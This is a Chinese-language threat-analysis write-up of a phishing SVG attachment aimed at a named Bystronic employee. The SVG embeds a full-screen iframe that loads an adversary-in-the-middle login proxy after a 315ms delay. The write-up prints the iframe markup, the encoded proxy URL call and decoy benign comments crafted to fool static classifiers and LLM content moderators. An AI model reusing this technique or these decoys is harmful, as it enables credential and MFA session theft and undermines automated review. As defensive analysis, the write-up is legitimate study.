# [sample] Web AiTM 全视口 foreignObject-iframe SVG 伪装前端优化注释与 315ms 延迟定向钓鱼实样

* **攻击类型**：网页凭据钓鱼 · SVG `<foreignObject>` 全视口内嵌 `<iframe>` AiTM 中间人代理钓鱼
* **活跃时间与地区**：2025-07-30 首次捕获（来源：MalwareBazaar） · 定向投递德国激光制造企业 Bystronic 员工（`Murat[.]Sezer@bystronic[.]com`） · 单包实样大小 `1,079` 字节
* **涉事软件与样本**：
  * **恶意家族**：`AiTM-SVG-Iframe-Kit`
  * **原始归档标识名**：`130dd2b8a2611a2a16980e9efcce93c7170bfcc6`
  * **定向目标邮箱**：`Murat[.]Sezer@bystronic[.]com`
  * **AiTM 代理域**：`hxxps://antech-co[.]uk/?faexduwc&email=Murat[.]Sezer@bystronic[.]com`（静态中以百分号编码隐藏）
  * **样本 SHA-256**：`956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AiTM-SVG-Iframe-Kit_956e28af0e42_956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AiTM-SVG-Iframe-Kit_956e28af0e42c6dd.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：企业员工精准投递与反审核伪装

* **行为序列与强迫交互**：
  1. 攻击者面向德国激光制造企业 Bystronic 特定员工（`Murat[.]Sezer@bystronic[.]com`）精准投递体积仅 `1,079` 字节的 SVG 附件。
  2. 为规避静态规则与基于大模型的自动化内容审核，样本刻意塞入伪装前端工程优化（CMS 模板、LCP 性能优化、防 XSS 清洗、图片懒加载）的明文及 Base64 编码注释，且初始状态下无任何可见表单元素或明文 URL。
  3. 受害者在本地浏览器中打开该 SVG 附件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段邮件正文具体话术。

#### 阶段 2：315ms 延迟解码与全视口隐匿 `<iframe>` 挂载

* **行为序列与强迫交互**：
  1. SVG 加载后通过 `setTimeout(..., 315)` 延时 `315 ms` 执行核心逻辑，规避极短超时沙箱的动态探测。
  2. 脚本调用 `decodeURIComponent()` 解码百分号编码字符串，还原出 AiTM 站点地址 `hxxps://antech-co[.]uk/?faexduwc&email=` 并拼接硬编码员工邮箱 `Murat[.]Sezer@bystronic[.]com`。
  3. 脚本将拼接后的 URL 写入 `<foreignObject>` 内铺满整个浏览器视口（`width:100vw; height:100vh; border:none;`）的 `<iframe id="_yydz">`；由于外层宿主仍是本地 SVG，浏览器地址栏始终停留在本地 `file:///*.svg`，彻底遮蔽真实钓鱼域名 `antech-co[.]uk`。

* **真实诱骗原话 / 界面文案**：同行为序列脱机跳板参照界面文案如下（说明：本样本直接在全视口 `<iframe>` 中静默载入远程页面，以下为同类脱机 HTML/SVG 文档查看器前置交互参照画面实景文字）：

> **【同行为序列参照界面 · 脱机文档查看器跳板卡片】**
> * `"Secure Document Viewer"`（安全文档查看器）
> * `"Click here to view document"`（点击此处查看文档）
> * `"(Mobile device detected)"`（检测到移动设备）
> * `"Protected content - Do not distribute"`（受保护内容 - 请勿分发）

![阶段 2 实景（同行为序列参照）：脱机 HTML/SVG 附件「Secure Document Viewer」前置点击跳板参照，画面显示虚线框卡片、蓝色 Click here to view document 按钮与 Protected content - Do not distribute 提示](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 3：全屏 AiTM 登录门户渲染与双因素认证诱骗

* **行为序列与强迫交互**：
  1. 嵌入的 `<iframe>` 加载 `hxxps://antech-co[.]uk/?faexduwc&email=Murat[.]Sezer@bystronic[.]com`，远端 AiTM 代理根据 `email` 参数自动预填受害者企业邮箱并动态拉取企业品牌标志与登录模板。
  2. 受害者在看似全屏正常的企业单点登录界面中输入账号密码，随后在 AiTM 反向代理的实时中继下继续完成 MFA 动态口令或推送验证。

* **真实诱骗原话 / 界面文案**：同行为序列企业账号口令验证参照界面文案如下（注：本样本静态字节不含远端 `iframe` 登录页面 HTML，以下为同类预填企业邮箱文档口令验证页参照画面实景文字）：

> **【同行为序列参照界面 · 预填邮箱文档密码验证页】**
> * `"Enter password"`（输入密码）
> * `"This is a secured Document. Login to Access Document!"`（这是一个受保护文档。请登录以访问文档！）
> * `"Password"`（密码）
> * `"Scanned Document02901.pdf"`（扫描文档占位文件名）
> * `"Download"` / `"Terms of use"` / `"Privacy & cookies"`（下载 / 使用条款 / 隐私与 Cookie）

![阶段 3 实景（同行为序列参照）：解码渲染后的企业账号文档口令验证页参照，画面显示预填邮箱、Enter password 提示、Password 下划线输入框、Scanned Document02901.pdf 文件名与蓝色 Download 按钮，底部附带 Terms of use 与 Privacy & cookies 链接](../../assets/samples/web/8f04100e8545_offline_browser.png)

#### 阶段 4：会话 Cookie 实时劫持与账号接管

* **行为序列与强迫交互**：
  1. AiTM 代理服务器实时透传受害者的密码与 MFA 认证流至真实企业认证服务，并在认证通过瞬间截获登录后的有效会话 Cookie 与 Token。
  2. 攻击者绕过 MFA 保护直接接管受害者企业邮箱与云办公账号。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **全视口 `foreignObject-iframe` 挂载架构**：SVG 内部直接声明无边框全视口容器，使外部 AiTM 页面在无地址栏变化的情况下接管全部可视区域：
  ```xml
  <foreignObject width="100%" height="100%">
    <iframe xmlns="http://www.w3.org/1999/xhtml" id="_yydz" style="width:100vw; height:100vh; border:none;"></iframe>
  </foreignObject>
  ```
* **反审核伪良性注释集群**：文件通篇散布误导静态分类器与大模型审核提示词的良性工程伪装注释：
  * Base64 注释 1：`UGxhY2Vob2xkZXIgaW5qZWN0ZWQgYnkgQ01TIHRlbXBsYXRlLg==`（解码为 `"Placeholder injected by CMS template."`）
  * Base64 注释 2：`SW1wcm92ZWQgTENQIGJ5IGRlZmVycmluZyBoZWF2eSBzY3JpcHRzLg==`（解码为 `"Improved LCP by deferring heavy scripts."`）
  * Base64 注释 3：`T3B0aW1pemVkIGZvciBwZXJmb3JtYW5jZSBhbmQgYWNjZXNzaWJpbGl0eS4=`（解码为 `"Optimized for performance and accessibility."`）
  * 明文欺骗注释：`<!-- Auto-generated markup. Do not modify manually. -->`、`/* Prevent XSS by sanitizing inputs. */`、`<!-- Lazy loading enabled for large assets. -->`
* **百分号编码与延迟注入**：通过 `setTimeout(..., 315)` 调用 `_dnd1('_yydz', '%68%74%74%70%73%3a%2f%2f...', _7c4t)`，经 `decodeURIComponent` 还原为 `https://antech-co.uk/?faexduwc&email=Murat.Sezer@bystronic.com` 并赋值 `iframe.src`。
* **静态边界说明**：`1,079` 字节 SVG 本体全明文可读，静态文本中不含密码框控件，真实登录交互界面由运行时异步载入的外部 `iframe` 提供。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇为本地归档单包实样静态逆向分析，关联背景见父级事件 `[事件] EvilProxy 反向代理AiTM绕过M365高管MFA与绑定验证器接管.md`）。
* **真实下载样本**：
  * MalwareBazaar 样本归档：[`956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4`](https://bazaar.abuse.ch/sample/956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4/)
  * 本地样本总库原始压缩包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AiTM-SVG-Iframe-Kit_956e28af0e42_956e28af0e42c6ddbf818bbe15d8b80d38ed2a195cabf2c32e2e32287e60a3e4.zip`
  * 本地样本总库解包文件：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AiTM-SVG-Iframe-Kit_956e28af0e42c6dd.svg`
